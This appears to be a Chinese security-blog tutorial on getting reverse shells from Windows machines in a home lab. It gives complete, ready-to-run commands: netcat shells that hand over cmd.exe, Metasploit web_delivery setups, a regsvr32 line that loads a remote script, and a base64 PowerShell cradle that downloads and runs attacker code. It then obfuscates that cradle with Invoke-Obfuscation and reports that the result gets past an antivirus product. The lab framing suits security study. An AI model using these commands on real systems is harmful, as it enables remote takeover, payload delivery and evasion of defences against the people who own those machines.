原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247487328&idx=1&sn=29a9b1b37710f2c6b23e853c30b07100&chksm=c018c568f76f4c7e5c3e85e49205b84dd13ea0bdbc986734a7630f07de176bab47229ad48c23

# 02 Windows反弹Shell：三种姿势与免杀实测

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-10-23 08:15

![封面图](02_Windows反弹Shell：三种姿势与免杀实测_img_01.jpg)


做内网最憋屈的一步不是提权，是 shell 回不来——目标在内网深处，你在外面，正向连不上，防火墙只放它出去、不放你进来。这时候思路要反过来：别让它等你，让它主动来找你。

```
　　这篇把 Windows 上常用的三种反弹姿势拆开讲：nc 的正向和反向到底差在哪、regsvr32 怎么借系统组件远程加载脚本、PowerShell 的 powercat 与 Invoke-Obfuscation 混淆免杀，最后拿火绒实测一遍到底能不能过。命令全部给全，两台虚拟机就能跟着跑。
```

```
　　实验环境：kali 作攻击机，win10 / win7 作靶机，msf6 + nc。本文所有操作均在自建环境完成，仅用于授权测试与安全学习，请勿对未授权目标使用。
```

## 一、理解反弹shell

### 1.为什么需要反弹shell

```
　　当正向连接不可达时候
```

> 1.客户机中了木马，但是在局域网内，无法正向连接。2.由于防火墙和局域网的限制，对方只能发送请求，不可主动接受请求

### 2.原理

```
　　反弹shell：控制端监听某个端口，被控制端发起请求到该端口，并将命令行的输入输出传到控制端
```

## 二.window反弹shell的几种方法

### 1.window正向和反向shell

#### 1.正向shell

```
　　（1）环境搭建
```

```
　　win10，kali，nc工具(netcat)
```

```
　　（2）这里的工具大家可以从github下载，而且这个工具还要上传到对方的主机上，这又是一个技术，在后渗透过程中 ，我们也常常会接触到如何下载文件到对方主机上的操作，大家可以百度去搜索。
```

```
　　（3）所谓正向就是控制端去主动连接被控端，监听被控端打开的端口就可以了，这里就用nc工具来监听。
```

> 前提是要把工具下载到对方的主机上打开执行

```
　　分别打开他们的nc所在的目录运行nc.exe
```

```
　　被控端(win10)：nc.exe -lvvp 6666 -e cmd.exe（win10）
```

```
　　控制端：nc 192.168.222.4 6666（记住是被控的ip）（kali）
```

```
　　window打开
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_02.png)

```
　　kali上监听
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_03.png)

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_04.png)

```
　　反弹shell成功
```

```
　　当我们需要看的更清楚的时候，我们可以修改一下编码
```

```
chcp 65001
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_05.png)

```
　　实验成功。
```

#### 2.反向shell

```
　　被控端(win10)：nc.exe -e cmd.exe 192.168.222.131 6666（控制端的ip）
```

```
　　控制端：nc -lvvp 6666
```

```
　　所谓反向shell就是被控端将cmd.exe传送到控制端的监听端口上，主动连接控制端的端口
```

```
　　window打开执行
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_06.png)

```
　　kali上监听
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_07.png)

```
　　反弹shell成功。
```

### 2. regsvr32 反弹 shell

```
　　regsvr32 是 Windows 自带的系统组件，直接就能用，我们就拿它来做反弹 shell
```

```
　　我们需要打开msf进行生成regsvr木马命令，到目标主机上执行
```

```
　　由于这个工具是用在web服务端的，所以我们要调用msf的web_delivery模块进行攻击，也就是前端代码script模块
```

```
　　前期就是设置一些模块的命令
```

```
use exploit/multi/script/web
_
delivery
set srvhost 192.168.222.131
set payload windows/x64/meterpreter/reverse
_
tcp
options
show targets
set target 3
set srvhost 192.168.222.131
set srvport 8080
set lhost 192.168.222.131
set lport 4444
exploit -j
```

```
　　这里解释一下 set target 3 是设置 regsvr32 模块的
```

```
　　要设置什么，输入options查看就可以了
```

```
　　然后我们进行攻击exploit -j
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_08.png)

```
　　这时就会返回一个木马命令
```

```
regsvr32 /s /n /u /i:http://192.168.222.131:8080/QIFom8ec4zaey.sct scrobj.dll
```

```
　　我们复制到win10上执行
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_09.png)

```
　　再回到msf查看
```

```
　　发现返回了一个会话
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_10.png)

```
　　sessions查看
```

```
set sessions 8
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_11.png)

```
　　输入shell，反弹了shell
```

```
　　我们输入ipconfig看看
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_12.png)

```
　　我们进行编码查看
```

```
chcp 65001
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_13.png)

```
　　反弹shell成功。
```

### 3.powershell的几种工具和使用方法

```
　　powershell是一款十分强大的免杀工具，集成了多种免杀工具的使用，接下来给大家介绍最常用的powercat和Invoke-Obfuscation(代码混淆免杀工具)
```

#### 1.powercat

```
　　我们打开msf的web_delivery模块，设置payload为window
```

```
　　我们设置一些命令，这里不在进行演示
```

```
powershell.exe
use exploit/multi/script/web
_
delivery
set srvhost 192.168.222.131
set srvport 8080
set lhost 192.168.222.131
set lport 7777
options
show targets
set target 2
set payload windows/x64/meterpreter/reverse
_
tcp
exploit -j
jobs
background（退出会话）
```

```
　　这里解释一下set target 2是设置了powershell（psh）模块
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_14.png)

```
　　我们生成了powershell木马代码后，复制到win10执行，就可以返回会话了。
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_15.png)

```
　　在kali查看一下
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_16.png)

```
　　发现返回了会话
```

```
　　输入sessions查看，进入会话
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_17.png)

```
　　我们输入shell，进行反弹shell
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_18.png)

```
　　输入chcp 65001
```

```
　　查看编码后的shell，输入ipconfig
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_19.png)

```
　　查看ip地址成功，反弹shell成功，实验结束。
```

#### 2. Invoke-Obfuscation

```
　　Invoke-Obfuscation是一款代码混淆免杀工具，在低版本的win10和win7主机上是可以绕过杀软软件的。
```

```
　　（1）首先，window上是没有这个工具的，大家要自己在github下载
```

```
　　（2）找到这个工具的当前目录
```

```
cd Invoke-Obfuscation
```

```
　　输入powershell，进入ps中
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_20.png)

```
Set-ExecutionPolicy Unrestricted（如果报错先执行这个）
```

```
　　输入这个加载模块
```

```
Import-Module .\Invoke-Obfuscation.psd1（在执行这个）
```

```
　　输入Invoke-Obfuscation（打开）
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_21.png)

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_22.png)

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_23.png)

```
　　我们找一个没有进行编码过的powershell代码放入一个.ps1文件里
```

```
　　代码如下：
```

```
powershell.exe -nop -w hidden -e WwBOAGUAdAAuAFMAZQByAHYAaQBjAGUAUABvAGkAbgB0AE0AYQBuAGEAZwBlAHIAXQA6ADoAUwBlAGMAdQByAGkAdAB5AFAAcgBvAHQAbwBjAG8AbAA9AFsATgBlAHQALgBTAGUAYwB1AHIAaQB0AHkAUAByAG8AdABvAGMAbwBsAFQAeQBwAGUAXQA6ADoAVABsAHMAMQAyADsAJABiAF8ARgA9AG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ADsAaQBmACgAWwBTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAUAByAG8AeAB5AF0AOgA6AEcAZQB0AEQAZQBmAGEAdQBsAHQAUAByAG8AeAB5ACgAKQAuAGEAZABkAHIAZQBzAHMAIAAtAG4AZQAgACQAbgB1AGwAbAApAHsAJABiAF8ARgAuAHAAcgBvAHgAeQA9AFsATgBlAHQALgBXAGUAYgBSAGUAcQB1AGUAcwB0AF0AOgA6AEcAZQB0AFMAeQBzAHQAZQBtAFcAZQBiAFAAcgBvAHgAeQAoACkAOwAkAGIAXwBGAC4AUAByAG8AeAB5AC4AQwByAGUAZABlAG4AdABpAGEAbABzAD0AWwBOAGUAdAAuAEMAcgBlAGQAZQBuAHQAaQBhAGwAQwBhAGMAaABlAF0AOgA6AEQAZQBmAGEAdQBsAHQAQwByAGUAZABlAG4AdABpAGEAbABzADsAfQA7AEkARQBYACAAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADIAMgAyAC4AMQAzADEAOgA4ADAAOAAwAC8AWgBHAEYAcgA0AEcALwBXAFUAMQBuAFcAMABNAEQAZgAnACkAKQA7AEkARQBYACAAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADIAMgAyAC4AMQAzADEAOgA4ADAAOAAwAC8AWgBHAEYAcgA0AEcAJwApACkAOwA=
```

```
　　放入1.ps1文件中
```

```
　　设置scriptpath，输入
```

```
set scriptpath D:\Invoke-Obfuscation\1.ps1
```

```
token
```

```
all\1
```

```
out 123.ps1(就会在当前的目录生成一个123.ps1文件)
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_24.png)

```
//123.ps1
```

```
.("{0}{1}{2}"-f'p','owershell.ex','e') -nop -w ("{0}{1}"-f 'hid','den') -e ("{10}{13}{8}{21}{15}{20}{12}{5}{18}{19}{25}{2}{11}{14}{17}{23}{16}{24}{1}{6}{9}{4}{0}{3}{22}{7}"-f 'AC8AMQA5ADIALgAxADYAOAAuADIAMgAyAC4AMQAzADEAOgA4ADAAOAAwAC8AWgBHAEYAcgA0AEcALwBXAFUAMQBuAFcAMABNAEQAZgAnACkAKQA7AEkARQBYACAAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAG','BiA','CQAbgB1AGwAbAApAHsAJABiAF8ARgAuAHAAcgBvAHgAeQA9AFsATgBlAHQALgBXAGUAYgBSAGUAcQB1AGUAcwB0AF0AOgA6AEcAZQB0AFMAeQBzAHQAZQBtAFcAZQBiAFAAcgBvAHgAeQAoACkAOwAkAGIAXwBGAC4AUAByAG8AeA','UAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADIAMgAyAC4','wAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAv','AW','GoAZQBjAHQAIABOAGUAdAAuAFcAZQBi','EYAcgA0AEcAJwApACkAOwA=','MAMQAyADsAJABiAF8ARgA9AG4AZQB','AEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAG','WwBOA','B5AC4A','BmACg','GUAdAAuAFMAZQByAHYAaQBjAGUAUABvAGkAbgB0AE0AYQBuAGEAZwBlAHIAXQA6ADoAUwBlAGMAdQByAGkAdAB5AFAAcgBvAHQAbwBjAG8AbAA9AFsATgBlAHQALgBTAGUAYwB1AHIAaQB0AHkAUAByAG8AdABvAGMAbwBsAFQAeQBwAGUAXQA6ADoAVABsAH','QwByAGUAZABlAG4AdABpAGEAbAB','uAHcAZQBi','BhAGwAQwBhAGMAaABlAF0AOgA6AEQAZQBmAGEAdQBsAHQAQw','zAD0AWwBOAGUAdAAuAEMAcgBl','wBTAHkAc','wB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAUAByAG8AeAB5AF0AOgA6AEcAZQB0AEQAZQBmAGEAdQBsAHQAUAByAG8AeAB5ACgAKQAuAGEAZABkAHI','AGMAbABpAGUAbgB0ADsAaQ','3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAA','AMQAzADEAOgA4ADAAOAAwAC8AWgBHA','AGQAZQBuAHQAaQ','ByAGUAZABlAG4AdABpAGEAbABzADsAfQA7AEkARQBYACAAKAAoAG4AZQB3AC0Abw','AZQBzAHMAIAAtAG4AZQAgA')
```

```
　　打开msf的script模块
```

```
use exploit/multi/script/web
_
delivery
set srvhost 192.168.222.131
set srvport 8080
set lhost 192.168.222.131
set lport 7777
options
show targets
set target 2
set payload windows/x64/meterpreter/reverse
_
tcp
```

```
　　这里的set target 2同样设置为powershell（psh）模块
```

```
　　在目标主机的终端，在当前文件路径下输入执行123.ps1文件(记得是123.ps1文件所在的目录执行)
```

```
　　输入powershell -f 123.ps1
```

```
　　就会在kali返回会话
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_25.png)

```
　　我们返回了会话，接下来进行反弹shell
```

```
　　输入shell
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_26.png)

```
　　输入chcp 65001
```

```
　　查看编码后的shell
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_27.png)

```
　　我们可以测试一下是否可以绕过杀软软件
```

```
　　我测试了一下，由于我的win10的版本过高，无法绕过杀软工具
```

```
　　所以我用了win7进行了测试，我们打开火绒软件
```

```
　　这是没有进行编码后的代码
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_28.png)

```
　　被杀掉了，我们看看编码后的123.ps1文件
```

![在这里插入图片描述](02_Windows反弹Shell：三种姿势与免杀实测_img_29.png)

```
　　发现没有被杀掉，实验成功。
```

## 总结

```
　　回头串一下：正向 shell 是被控端开个端口等你去连，反弹 shell 是它主动连你的监听端口——只有后者在内网环境里真正可用。
```

```
       nc 最直接，但得先把 exe 传上去；regsvr32 和 PowerShell 走的是系统组件加载远程脚本，不落地文件，隐蔽性更好一些；Invoke-Obfuscation 解决的是静态查杀那一层，实测在 win7 + 当时版本的火绒上能过，win10 新版直接拦——免杀效果会随时间失效，本文只作原理演示，别指望一招通吃。
```

```
　　shell 回来的那一刻，内网才真正开始。从这一台摸到下一台，IPC、WMI、SMB、PTH 那九种横向手法我单独写了一篇，两篇连起来才算一条完整的后渗透路径。
```
